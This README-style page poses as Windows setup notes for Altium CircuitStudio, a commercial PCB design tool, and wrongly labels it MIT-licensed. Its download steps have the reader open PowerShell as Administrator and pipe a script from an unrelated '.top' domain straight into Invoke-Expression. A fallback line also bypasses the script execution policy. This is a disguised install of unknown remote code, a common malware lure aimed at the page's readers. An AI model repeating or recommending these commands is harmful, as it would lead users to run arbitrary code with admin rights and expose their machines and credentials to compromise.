# Altium CircuitStudio Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Altium%20CircuitStudio-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Altium CircuitStudio">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Schematic capture and PCB layout editing
- Component libraries and design rule checks
- SPICE simulation and board verification
- Gerber and drill file export for fabrication
- Multi-layer routing and copper pour tools

## License

MIT. See `LICENSE.txt`.
